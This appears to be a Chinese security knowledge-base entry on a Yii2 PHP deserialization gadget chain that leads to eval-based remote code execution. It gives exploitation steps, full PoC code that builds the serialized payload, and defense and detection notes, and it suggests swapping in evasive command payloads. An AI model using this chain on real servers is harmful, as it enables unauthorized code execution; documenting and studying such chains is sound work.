---
id: web-php-deserialization-yii2-context-testsuite-faker-generator-mockclass-eval
title: Yii2 <=2.0.39 POP 链：Context::__destruct 遍历 TestSuite 触发 Generator::__call，formatters 回调到 MockClass::generate 的 eval
type: scenario
domain: web
path: web/php/deserialization
technique: yii2-context-testsuite-faker-generator-mockclass-eval
tags:
- php
- deserialization
- pop-chain
- yii2
- phpunit
- faker
- magic-method
- eval
- rce
cve: []
severity: high
confidence: high
affected_versions: Yii2 <= 2.0.39
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1039
  verified_at: '2026-12-10T10:34:43+08:00'
  notes: 已对照原文与图片核对：Context::__destruct foreach arrays→TestSuite::getIterator($iteratorFilter->factory($iterator,$this))→Faker Generator::__call→format(call_user_func_array(getFormatter,...))→MockClass::generate 的 eval(classCode) 与源码截图 03/04/05/06/07 一致；PoC 与原文 exp 相同，PHP 7.3.4 phpinfo 回显见图 08；affected_versions 依原文版本限制 <=2.0.39 保留；与 CVE-2020-15148 链（BatchQueryResult→CreateAction）触发与 sink 均不同，非重复；未实际复现环境
url: /docs/web/php/deserialization/web-php-deserialization-yii2-context-testsuite-faker-generator-mockclass-eval/
draft: false
kb_aliases:
- Yii2 反序列化链
- Context __destruct
- IteratorAggregate getIterator
- PHPUnit TestSuite iteratorFilter
- Faker Generator __call factory
- MockClass generate eval
- yii-basic-app 2.0.39
---

## 一句话结论

Yii2 发行包（原文为 `yii-basic-app-2.0.39`，含 PHPUnit/Faker 的 dev 依赖）在应用对不可信数据 `unserialize()` 时，可用 `SebastianBergmann\RecursionContext\Context::__destruct()` 的 `foreach ($this->arrays ...)` 遍历一个 `IteratorAggregate`（`PHPUnit\Framework\TestSuite`）触发其 `getIterator()`；后者对可控的 `iteratorFilter` 调用不存在的 `factory()` 方法，转入 `Faker\Generator::__call → format → call_user_func_array(getFormatter(...), ...)`，把 `formatters['factory']` 里攻击者布置的 `[MockClass, 'generate']` 执行到 `MockClass::generate()` 中的 `eval($this->classCode)`，实现任意代码执行。

## 原理

- **入口 `Context::__destruct`**：析构体执行 `foreach ($this->arrays as &$array) { if (is_array($array)) { ... } }`；`arrays` 完全由序列化数据控制。若 `arrays` 是实现了 `IteratorAggregate` 的对象，PHP 的 `foreach` 会先调用该对象的 `getIterator()`——这是本链从「析构」进入「框架可迭代类」的跳板。
- **`TestSuite::getIterator()` 转发**：`PHPUnit\Framework\TestSuite::getIterator()` 在 `iteratorFilter !== null` 时执行 `$iterator = $this->iteratorFilter->factory($iterator, $this);`。`iteratorFilter` 属性可控；把它设为 `Faker\Generator`，由于 Generator 没有 `factory()` 方法，这次调用落入 `Generator::__call('factory', [TestSuiteIterator, TestSuite])`。
- **`Generator::__call` 的调用转发**：`__call` 直接 `return $this->format($method, $attributes);`，`format()` 执行 `call_user_func_array($this->getFormatter($formatter), $arguments)`；`getFormatter()` 在 `isset($this->formatters[$formatter])` 时原样返回映射值。`formatters` 由反序列化数据控制，因此 `formatters['factory'] = [MockClass 实例, 'generate']` 就等价于一次「任意 callable 调用」，且参数沿 `factory(TestSuiteIterator, TestSuite)` 传入。
- **sink `MockClass::generate` 的 eval**：`PHPUnit\Framework\MockObject\MockClass::generate()` 开头 `if (!class_exists($this->mockName, false)) { eval($this->classCode); }`。`mockName` 设为非限定类名（如 `MockClass`，全局命名空间下不存在）即条件为真；`classCode` 可控（本例 `phpinfo();`），`eval` 直接执行。generate 声明为无参、返回 `string`，但 PHP 用户函数忽略多余实参，链可以正常进入。
- **为什么要绕这一圈**：`Context::__destruct` 只能「遍历」一个对象并触发其迭代方法，无法直接调任意函数；`TestSuite::getIterator` 恰好把 `iteratorFilter` 当作可调用对象调用缺失方法，触发 `__call`；`Faker\Generator` 又把「方法名」映射到任意 callable——三段拼起来才把「析构时的属性遍历」升级成「带参任意调用」。
- **执行时序**：`unserialize()` 返回后对象图析构触发 `Context::__destruct`；`eval` 在 `generate()` 内立即执行，之后 `getIterator()` 因返回值不是 `Iterator` 抛 `TypeError` 也已无影响（副作用已发生，响应中 phpinfo 正常输出）。
- **修复**：后续发行包中的 `Faker\Generator` 增加 `__wakeup() { $this->formatters = []; }`，使 `formatters` 在反序列化后不可控、`getFormatter()` 只能返回空，链断。

## 触发条件

- Yii2 <= 2.0.39 的发行包（原文用 `yii-basic-app-2.0.39.tgz`，PHP 7.3.4 复现）；关键前提是 `vendor/` 中存在 `fakerphp/faker`（Generator 无 `__wakeup` 的版本）、`phpunit/phpunit`（TestSuite、MockObject\MockClass）与 `sebastian/recursion-context`（Context）——这些来自 dev 依赖或发行包自带的 `vendor/`，生产 `composer install --no-dev` 时可能不存在。
- 应用存在对不可信数据的 `unserialize()` 入口（原文自建 `unserialize(base64_decode(Yii::$app->request->get('input')))`）。
- `Context::$arrays`、`TestSuite::$iteratorFilter`、`Generator::$formatters` 等属性均可经序列化数据写入（public/protected 属性按 PHP 反序列化规则可控）。

## 利用步骤

1. 确认目标 Yii2 版本与 vendor：存在 `sebastian/recursion-context`、`phpunit/phpunit`、`fakerphp/faker`，且 `Faker\Generator` 尚无 `__wakeup`。
2. 构造对象图：`Context.arrays = TestSuite`；`TestSuite.iteratorFilter = Faker\Generator`；`Generator.formatters['factory'] = [MockClass, 'generate']`；`MockClass.mockName = 'MockClass'`（不存在的类名）、`classCode = 'phpinfo();'`。
3. 序列化 → base64 → 通过入口传入，触发 `unserialize()`。
4. 析构时 `foreach` 调 `TestSuite::getIterator()` → `Generator::__call('factory', ...)` → `call_user_func_array([MockClass,'generate'], ...)` → `eval('phpinfo();')`。
5. 将 `classCode` 换成命令执行/免杀 payload 即 RCE；`phpinfo` 成功即证明链通。

## PoC

原文 exp（PHP 7.3.4 验证通过，执行后输出 phpinfo 页面）：

```php
<?php
namespace PHPUnit\Framework\MockObject {
    final class MockClass {
        public $mockName;
        public $classCode;
        public function __construct() {
            $this->mockName = "MockClass";       // 全局命名空间不存在此类 -> class_exists=false
            $this->classCode = "phpinfo();";      // eval 的内容
        }
    }
}
namespace PHPUnit\Framework {
    class TestSuite { public $iteratorFilter; }
}
namespace Faker {
    use PHPUnit\Framework\MockObject\MockClass;
    class Generator {
        public $formatters;
        public $aaa;
        public function __construct() {
            $this->formatters['factory'] = [new MockClass(), 'generate'];
        }
    }
}
namespace SebastianBergmann\RecursionContext {
    final class Context { public $arrays; }
    $a = new Context();
    $a->arrays = new \PHPUnit\Framework\TestSuite();
    $a->arrays->iteratorFilter = new \Faker\Generator();
    echo base64_encode(serialize($a));
}
```

## 变体与关联

- 同触发链、不同中间层与 sink：`iteratorFilter` 换成 `Faker\ValidGenerator` 可调 `call_user_func($this->validator, $res)` 直接执行 `system`，对应 Yii2 <=2.0.45，见 [[web-php-deserialization-yii2-context-testsuite-faker-validgenerator-system]]。
- 同 sink 不同触发：CakePHP 5 用 RejectedPromise/BehaviorRegistry 把任意无参方法调到 `MockClass::generate` 的 eval，见 [[web-php-deserialization-cakephp5-rejectedpromise-behaviorregistry-mockclass-eval]]。
- 同组件不同触发：Yii2 CVE-2020-15148 用 `BatchQueryResult::__destruct` 触发 Faker Generator `__call` 到 `CreateAction::run` 的 `call_user_func`，见 [[web-php-deserialization-yii2-cve-2020-15148-batchqueryresult-faker-createaction]]、[[web-php-deserialization-yii2-cve-2020-15148-runprocess-faker-formatters-dbtarget]]。
- 修复与绕过：新版 `Generator::__wakeup` 置空 `formatters`；Laravel 5.4 链用 `R` 引用 + 其他析构写回对冲该置空，见 [[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]。

## 检测与防御

- 根本防御：不对不可信输入调用 `unserialize()`；必须序列化时使用 `allowed_classes` 白名单或 JSON 等无对象注入的格式。
- 依赖治理：生产环境移除 phpunit/faker 等 dev 依赖（`composer install --no-dev`）；升级 Yii2/发行包使 Faker 带 `__wakeup` 清空 `formatters`。
- 检测（分析侧）：对象图中同时出现 `SebastianBergmann\RecursionContext\Context`、`PHPUnit\Framework\TestSuite`、`Faker\Generator` 是典型链形；`formatters` 键映射到 `[对象,'generate']` 且 `MockClass.mockName` 为不存在类名时高度可疑。
- 检测（运行时）：`eval` 静态扫描需覆盖 PHPUnit MockClass；运行期捕获「析构/迭代期间的异常调用与 eval」、监控 unserialize 参数中的类名集合。
